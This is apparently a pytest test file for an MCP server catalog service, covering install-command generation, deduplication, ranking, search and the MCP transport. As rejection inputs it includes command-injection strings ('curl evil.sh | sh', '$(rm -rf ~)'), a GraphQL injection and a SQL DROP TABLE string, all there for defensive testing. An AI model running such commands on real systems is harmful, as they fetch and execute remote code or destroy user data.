"""Catalog quality: names, install commands, what is shown, search order, MCP transport."""

from __future__ import annotations

import json
import sqlite3

import pytest

import api.db
from api import quality
from api.scripts import github_backfill, quality_pass
from api.scripts.migrate_v3_fts import install as fts_install


def row(i, **kw):
    base = {
        "id": i, "name": f"Server {i}", "slug": f"s{i}", "description": f"Does unique thing number {i} for you all day",
        "url": None, "github_url": f"https://github.com/o{i}/r{i}", "category": "database", "install_command": None,
        "author": None, "stars": 0, "source": "github", "raw_name": None, "install_kind": None, "repo_status": None,
    }
    base.update(kw)
    return base


# ---------- names

@pytest.mark.parametrize("name,slug,author,want", [
    ("Slack Slack", "mcpso-playwright-microsoft", "microsoft", "Playwright"),
    ("Umut Naci", "mcpso-firecrawl-firecrawl", "firecrawl", "Firecrawl"),
    ("Introduction", "mcpso-mcp-odbc-server", "x", "Mcp Odbc Server"),
    # A name that merely differs from a generic repo name is the better one.
    ("Inbox Zero AI", "mcpso-mcp-server-elie222", "elie222", None),
    ("OpenSumi", "mcpso-core", "opensumi", None),
    ("Playwright MCP", "mcpso-playwright-mcp", "microsoft", None),
])
def test_corrected_name(name, slug, author, want):
    assert quality.corrected_name(name, slug, author, "mcp.so") == want


def test_only_mcpso_names_are_touched():
    assert quality.corrected_name("Slack Slack", "playwright", "x", "github") is None


# ---------- install commands: the inputs are third-party and end up pasted into a shell

@pytest.mark.parametrize("server", [
    {"packages": [{"registryType": "npm", "identifier": "foo; curl evil.sh | sh"}]},
    {"packages": [{"registryType": "npm", "identifier": "$(rm -rf ~)"}]},
    {"packages": [{"registryType": "pypi", "identifier": "foo bar"}]},
    {"packages": [{"registryType": "oci", "identifier": "foo`id`/bar"}]},
    {"remotes": [{"type": "streamable-http", "url": "https://x.example/mcp; rm -rf ~"}]},
    {"remotes": [{"type": "streamable-http", "url": "http://x.example/mcp"}]},
    {"remotes": [{"type": "streamable-http", "url": "https://{tenant}.example/mcp"}]},
])
def test_registry_install_refuses_what_is_unsafe_to_paste(server):
    assert quality.registry_install(server) == (None, None, [])


def test_registry_install_prefers_a_remote_and_lists_what_it_needs():
    kind, cmd, needs = quality.registry_install({
        "remotes": [{"type": "streamable-http", "url": "https://x.example/mcp",
                     "headers": [{"name": "Authorization", "isRequired": True}]}],
        "packages": [{"registryType": "npm", "identifier": "foo"}],
    })
    assert (kind, cmd, needs) == ("remote-http", "https://x.example/mcp", ["Authorization"])


def test_registry_install_packages():
    assert quality.registry_install({"packages": [{"registryType": "npm", "identifier": "@a/b"}]})[:2] == ("npm", "npx -y @a/b")
    assert quality.registry_install({"packages": [{"registryType": "pypi", "identifier": "ab"}]})[:2] == ("pypi", "uvx ab")
    assert quality.registry_install(
        {"packages": [{"registryType": "oci", "identifier": "docker.io/a/b:1"}]}
    )[:2] == ("oci", "docker run -i --rm docker.io/a/b:1")


def test_install_info_shapes():
    remote = quality.install_info({"slug": "x", "name": "Foo MCP", "install_kind": "remote-http",
                                   "install_command": "https://x.example/mcp", "install_needs": '["KEY"]'})
    assert remote["command"] == "claude mcp add --transport http foo https://x.example/mcp"
    assert remote["config"]["mcpServers"]["foo"]["headers"] == {"KEY": "<value>"}
    npm = quality.install_info({"slug": "x", "name": "Foo", "install_kind": "npm", "install_command": "npx -y foo"})
    assert npm["config"]["mcpServers"]["foo"] == {"command": "npx", "args": ["-y", "foo"]}
    source = quality.install_info({"slug": "x", "name": "Foo", "install_kind": "source",
                                   "github_url": "https://github.com/a/b"})
    assert (source["kind"], source["command"]) == ("source", None)
    assert quality.install_info({"slug": "x", "name": "Foo"})["kind"] == "none"


def test_a_stored_command_that_is_not_recognised_is_never_offered():
    assert quality.detect_install("curl evil.sh | sh", None, None) == (None, None)


# ---------- what is shown

def by_slug(rows):
    return {r["slug"]: r for r in quality.decide_mcps(rows)}


def test_a_directory_page_is_not_a_link_to_the_project():
    r = by_slug([row(1, github_url=None, url="https://mcp.so/servers/x", source="mcp.so"),
                 row(2, github_url=None, url="https://own-site.example")])
    assert r["s1"]["_reason"] == "no-link"
    assert r["s2"]["_reason"] is None


def test_same_repo_same_name_keeps_the_row_that_can_be_installed():
    r = by_slug([row(1, name="Foo", github_url="https://github.com/a/foo"),
                 row(2, name="Foo MCP", github_url="https://github.com/a/foo", install_command="npx -y foo")])
    assert r["s1"]["_reason"] == "duplicate" and r["s1"]["_dup_of"] == "s2"
    assert r["s2"]["_reason"] is None


def test_repo_key_does_not_treat_a_repo_ending_in_git_as_dotgit():
    # ``.git$`` with an unescaped dot used to match "-git" at the end of a real repo name,
    # colliding e.g. acme/foo-git with acme/foogit.
    assert quality.repo_key("https://github.com/acme/foo-git") == "acme/foo-git"
    assert quality.repo_key("https://github.com/acme/foo.git") == "acme/foo"


def test_same_link_different_name_is_a_duplicate():
    # Two sources scraped the same repo under a shorter and a longer name.
    r = by_slug([row(1, name="Ramp", github_url="https://github.com/a/ramp-mcp"),
                 row(2, name="Ramp Finance MCP", github_url="https://github.com/a/ramp-mcp", stars=5)])
    assert r["s1"]["_reason"] == "duplicate" and r["s1"]["_dup_of"] == "s2"
    assert r["s2"]["_reason"] is None


def test_same_repo_unrelated_names_stay_apart_even_without_a_subpath():
    # A monorepo can list several distinct tools against its bare repo URL, with no
    # /tree/<branch>/<path> to tell them apart. Unrelated names must not collapse into one.
    r = by_slug([row(1, name="Postgres", github_url="https://github.com/mono/repo"),
                 row(2, name="Slack", github_url="https://github.com/mono/repo")])
    assert r["s1"]["_reason"] is None
    assert r["s2"]["_reason"] is None


def test_same_link_merge_ignores_a_trailing_slash_and_case():
    r = by_slug([row(1, name="Ramp", github_url="https://github.com/A/Ramp-MCP/"),
                 row(2, name="Ramp Finance MCP", github_url="https://github.com/a/ramp-mcp", stars=5)])
    assert r["s1"]["_reason"] == "duplicate" and r["s1"]["_dup_of"] == "s2"


def test_monorepo_subpaths_never_collapse_even_with_overlapping_words():
    # Distinct subpaths are distinct links: name overlap alone must not merge them.
    r = by_slug([row(1, name="AWS Cost", github_url="https://github.com/awslabs/mcp/tree/main/src/cost-mcp"),
                 row(2, name="AWS Cost Explorer", github_url="https://github.com/awslabs/mcp/tree/main/src/cost-explorer-mcp")])
    assert r["s1"]["_reason"] is None
    assert r["s2"]["_reason"] is None


def test_mcpso_row_that_is_a_listed_repo_is_a_duplicate_of_it():
    r = by_slug([row(1, name="Whatever", slug="mcpso-foo-acme", author="acme", github_url=None,
                     url="https://mcp.so/servers/foo", source="mcp.so"),
                 row(2, name="Foo", github_url="https://github.com/acme/foo")])
    assert r["mcpso-foo-acme"]["_dup_of"] == "s2"


def test_monorepo_stars_are_shared_for_ranking():
    r = by_slug([row(i, name=f"Tool {i}", stars=9000, github_url="https://github.com/mono/repo") for i in range(1, 4)])
    assert all(x["_scope"] == "repo-shared" and x["_rank"] == 3000 for x in r.values())


def test_mcpso_stars_are_unverified_and_do_not_rank():
    r = by_slug([row(1, github_url=None, url="https://own.example", source="mcp.so", stars=147952)])
    assert r["s1"]["_scope"] == "unverified" and r["s1"]["_rank"] == 0
    assert quality.present_mcp({"stars": 147952, "stars_scope": "unverified"})["stars"] is None


def test_scaffold_clones_are_hidden_but_a_starred_one_stays():
    rows = [row(i, name="Weather MCP Server", description=f"Clone number {i} of the scaffold, with its own words")
            for i in range(1, quality.TEMPLATE_MIN_ROWS + 1)]
    rows.append(row(99, name="Weather MCP Server", stars=500, description="The one people actually use, and starred"))
    r = by_slug(rows)
    assert r["s1"]["_reason"] == "template-clone"
    assert r["s99"]["_reason"] is None


def test_gone_repo_and_empty_fork_are_hidden_unless_installable():
    r = by_slug([row(1, repo_status="gone"), row(2, repo_status="fork"), row(3, repo_status="fork", stars=50),
                 row(4, repo_status="gone", install_command="npx -y foo")])
    assert r["s1"]["_reason"] == "repo-gone"
    assert r["s2"]["_reason"] == "fork"
    assert r["s3"]["_reason"] is None
    assert r["s4"]["_reason"] is None


def test_awesome_list_is_not_a_server():
    assert by_slug([row(1, github_url="https://github.com/a/awesome-mcp-servers")])["s1"]["_reason"] == "not-a-server"


def test_general_rows_are_reclassified_and_others_left_alone():
    r = by_slug([row(1, category="general", description="Long term memory: a persistent memory layer for agents"),
                 row(2, category="legal", description="persistent memory for lawyers, all of them"),
                 row(3, category="general", description="Nothing recognisable here at all, sorry")])
    assert r["s1"]["_category"] == "notes-knowledge"
    assert r["s2"]["_category"] == "legal"
    assert r["s3"]["_category"] == "general"


def test_topics_decide_before_the_description():
    assert quality.classify_general("Foo", "Handles your weather needs", "knowledge-graph,mcp") == "notes-knowledge"


def test_exact_topic_wins_over_the_fuzzy_description_rules():
    # "sqlite" is an exact topic match (database); the description alone would hit
    # browser-automation's \bbrowsers?\b rule first if topics were not checked first.
    assert quality.classify_general("Foo", "A browser extension that talks to sqlite", "sqlite,cli") == "database"


def test_exact_topic_reaches_categories_with_no_text_rule():
    assert quality.classify_general("Foo", "Nothing recognisable here", "legal-tech,mcp") == "legal"
    assert quality.classify_general("Foo", "Nothing recognisable here", "travel,mcp") == "travel-location"


def test_skill_repeated_per_harness_in_one_repo_collapses():
    rows = quality.decide_skills([
        {"id": 1, "name": "pg-patterns", "slug": "a", "description": "One text", "url": "https://github.com/m/r/tree/main/.cursor/pg-patterns", "stars": 100},
        {"id": 2, "name": "pg-patterns", "slug": "b", "description": "Other text", "url": "https://github.com/m/r/tree/main/.kiro/pg-patterns", "stars": 100},
        {"id": 3, "name": "other", "slug": "c", "description": None, "url": "https://github.com/m/r/tree/main/other", "stars": 100},
        {"id": 4, "name": "agent cap", "slug": "d", "description": None, "url": None, "stars": None},
    ])
    r = {x["slug"]: x for x in rows}
    assert r["b"]["_reason"] == "duplicate" and r["b"]["_dup_of"] == "a"
    assert r["a"]["_scope"] == "repo-shared" and r["a"]["_rank"] == 50  # a + c share the repo
    assert r["d"]["_reason"] == "agent-capability"


def test_skill_same_link_different_name_is_a_duplicate():
    rows = quality.decide_skills([
        {"id": 1, "name": "Ramp", "slug": "a", "description": None, "url": "https://github.com/a/ramp-mcp", "stars": 0},
        {"id": 2, "name": "Ramp Finance MCP", "slug": "b", "description": None, "url": "https://github.com/a/ramp-mcp", "stars": 5},
    ])
    r = {x["slug"]: x for x in rows}
    assert r["a"]["_dup_of"] == "b"


# ---------- github backfill

def test_graphql_only_gone_on_not_found():
    payload = {
        "data": {"r0": {"stargazerCount": 5}, "r1": None, "r2": None},
        "errors": [{"type": "NOT_FOUND", "path": ["r1"]}, {"type": "RATE_LIMITED", "path": ["r2"]}],
    }
    out = github_backfill.parse_response(["a/b", "c/d", "e/f"], payload)
    assert out == {"a/b": {"stargazerCount": 5}, "c/d": None}  # e/f unanswered, so not marked


@pytest.mark.parametrize("repo", ['a"b/c', "a/b/c", "a/..", "a b/c", 'x/y") { id } evil: repository(owner:"z', None])
def test_only_clean_names_reach_the_query(repo):
    assert not github_backfill.valid_repo(repo)


# ---------- API, on a real index

@pytest.fixture()
def catalog_db(client):
    db = sqlite3.connect(api.db.DB_PATH)
    db.executescript("DELETE FROM mcp_servers; DELETE FROM skills;")
    rows = [
        # name, slug, description, url, github, stars, source, install, kind
        ("Douyin Downloader", "douyin", "Stores results in Postgres for you", None, "https://github.com/x/douyin", 21000, "github", None, None),
        ("Postgres MCP", "pg", "Query your database", None, "https://github.com/y/pg-mcp", 50, "github", "npx -y pg-mcp", "npm"),
        ("Settings Sync", "settings", "Syncs app settings", None, "https://github.com/x/set", 90, "github", None, None),
        ("Say TTS", "tts", "Text to speech", None, "https://github.com/x/tts", 5, "github", None, None),
        ("Hidden Listing", "hid", "Postgres on a directory page only", "https://mcp.so/servers/hid", None, 9000, "mcp.so", None, None),
    ]
    for r in rows:
        db.execute(
            "INSERT INTO mcp_servers(name, slug, description, url, github_url, stars, source, install_command, "
            "install_kind, category, status) VALUES(?,?,?,?,?,?,?,?,?,'general','active')", r)
    db.commit()
    db.close()
    fts_install(quiet=True, force=True)
    quality_pass.main(["--apply"])
    return client


def names(resp):
    return [r["name"] for r in resp.json()]


def test_a_name_match_beats_a_starred_mention(catalog_db):
    assert names(catalog_db.get("/v1/mcps?q=postgres"))[:2] == ["Postgres MCP", "Douyin Downloader"]


def test_words_match_whole_so_tts_does_not_find_settings(catalog_db):
    assert names(catalog_db.get("/v1/mcps?q=tts")) == ["Say TTS"]


def test_hidden_rows_stay_out_unless_asked_and_stay_reachable(catalog_db):
    assert "Hidden Listing" not in names(catalog_db.get("/v1/mcps?q=postgres"))
    assert "Hidden Listing" in names(catalog_db.get("/v1/mcps?q=postgres&include_hidden=true"))
    detail = catalog_db.get("/v1/mcp/hid").json()
    assert detail["hidden_reason"] == "no-link" and detail["stars"] is None


def test_botmarket_lists_itself_and_rest_and_mcp_agree(catalog_db):
    me = catalog_db.get("/v1/mcps?q=botmarket").json()[0]
    assert me["install"]["url"] == "https://botmarket.bot/mcp"
    rest = names(catalog_db.get("/v1/mcps?q=postgres&limit=5"))
    out = catalog_db.post("/mcp", json={"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {
        "name": "search_mcps", "arguments": {"query": "postgres", "limit": 5}}}).json()
    assert [m["name"] for m in out["result"]["structuredContent"]["mcps"]] == rest


def test_search_tool_spans_kinds_and_install_reaches_the_agent(catalog_db):
    out = catalog_db.post("/mcp", json={"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {
        "name": "search", "arguments": {"query": "postgres"}}}).json()["result"]["structuredContent"]
    assert set(out) >= {"mcps", "skills", "tools", "agents", "totals"}
    assert out["mcps"][0]["install"]["command"] == "claude mcp add postgres -- npx -y pg-mcp"


def test_stats_count_what_is_shown(catalog_db):
    stats = catalog_db.get("/v1/stats").json()
    assert stats["mcps_indexed"] == stats["mcps"] + 1
    assert stats["mcps_installable"] >= 2


def test_quality_pass_is_idempotent(catalog_db):
    before = catalog_db.get("/v1/mcps?q=postgres").json()
    quality_pass.main(["--apply"])
    assert catalog_db.get("/v1/mcps?q=postgres").json() == before


# ---------- MCP transport

def test_initialize_tells_the_agent_how_to_use_it(client):
    out = client.post("/mcp", json={"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}}).json()
    assert "search" in out["result"]["instructions"]


def test_a_notification_gets_202_and_no_body(client):
    r = client.post("/mcp", json={"jsonrpc": "2.0", "method": "notifications/initialized"})
    assert r.status_code == 202 and r.content == b""


def test_get_mcp_explains_itself_but_refuses_an_event_stream(client):
    page = client.get("/mcp")
    assert page.status_code == 200 and "claude mcp add" in json.dumps(page.json())
    assert client.get("/mcp", headers={"Accept": "text/event-stream"}).status_code == 405


def test_llms_txt_leads_with_how_to_connect(client):
    body = client.get("/llms.txt").text
    assert "claude mcp add --transport http botmarket" in body
    assert body.index("claude mcp add") < body.index("## Stats")


def test_a_query_with_no_matches_is_an_empty_answer_everywhere(catalog_db):
    for path in ("/v1/mcps", "/v1/skills", "/v1/tools", "/v1/agents"):
        r = catalog_db.get(path, params={"q": "zzznothingmatchesthis"})
        assert r.status_code == 200 and r.json() == [] and r.headers["X-Total-Count"] == "0", path
    out = catalog_db.get("/v1/search", params={"q": "zzznothingmatchesthis"}).json()
    assert out["mcps"] == [] and out["skills"] == [] and out["tools"] == []
    tool = catalog_db.post("/mcp", json={"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {
        "name": "search", "arguments": {"query": "zzznothingmatchesthis"}}}).json()
    assert tool["result"]["structuredContent"]["totals"]["mcps"] == 0


@pytest.mark.parametrize("q", ['"', "(", "a AND", "NEAR(x", "*", "c++", "foo:bar", "'; DROP TABLE skills; --"])
def test_odd_queries_never_break_the_index(catalog_db, q):
    assert catalog_db.get("/v1/mcps", params={"q": q}).status_code == 200
    assert catalog_db.get("/v1/skills", params={"q": q}).status_code == 200


def test_registry_domain_proof_is_served(client):
    r = client.get("/.well-known/mcp-registry-auth")
    assert r.status_code == 200 and r.text.startswith("v=MCPv1; k=ed25519; p=")
